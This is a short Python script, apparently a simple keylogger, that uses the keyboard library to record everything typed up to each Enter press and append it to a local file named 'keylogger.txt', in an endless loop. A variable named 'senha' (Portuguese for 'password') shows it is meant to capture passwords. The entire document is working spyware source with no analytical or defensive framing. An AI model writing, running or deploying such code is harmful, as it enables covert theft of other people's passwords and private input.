import keyboard as key 

arquivo = 'keylogger.txt' 

while True:
    with open(arquivo, 'a') as path:
        evento = key.record('enter') 
        senha = list(key.get_typed_strings(evento))
        
        path.write('\n')
        path.write(senha[0])
